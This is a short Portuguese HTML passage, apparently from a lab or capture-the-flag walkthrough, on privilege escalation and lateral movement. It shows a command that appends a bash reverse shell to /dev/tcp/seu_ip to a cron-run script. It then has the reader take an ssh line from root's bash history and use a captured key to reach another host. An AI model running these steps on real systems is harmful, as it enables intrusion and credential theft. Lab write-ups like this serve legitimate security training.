<section>
    <h2>Escalada e movimentação lateral</h2>
    <p>Após ganhar shell na aplicação, liste o diretório da aplicação e edite rotina.sh inserindo um comando reverso.</p>
    <pre>echo "bash -c 'bash -i >& /dev/tcp/seu_ip/9001 0>&1'" >> rotina.sh</pre>
    <p>O cron do root executará em até um minuto. Depois leia /root/.bash_history para encontrar a linha de ssh salva.</p>
    <pre>ssh visitante@movimento -p 2222</pre>
    <p>Utilize a chave que você capturar na pasta /backup para acessar a terceira máquina exposta com ssh aberto.</p>
</section>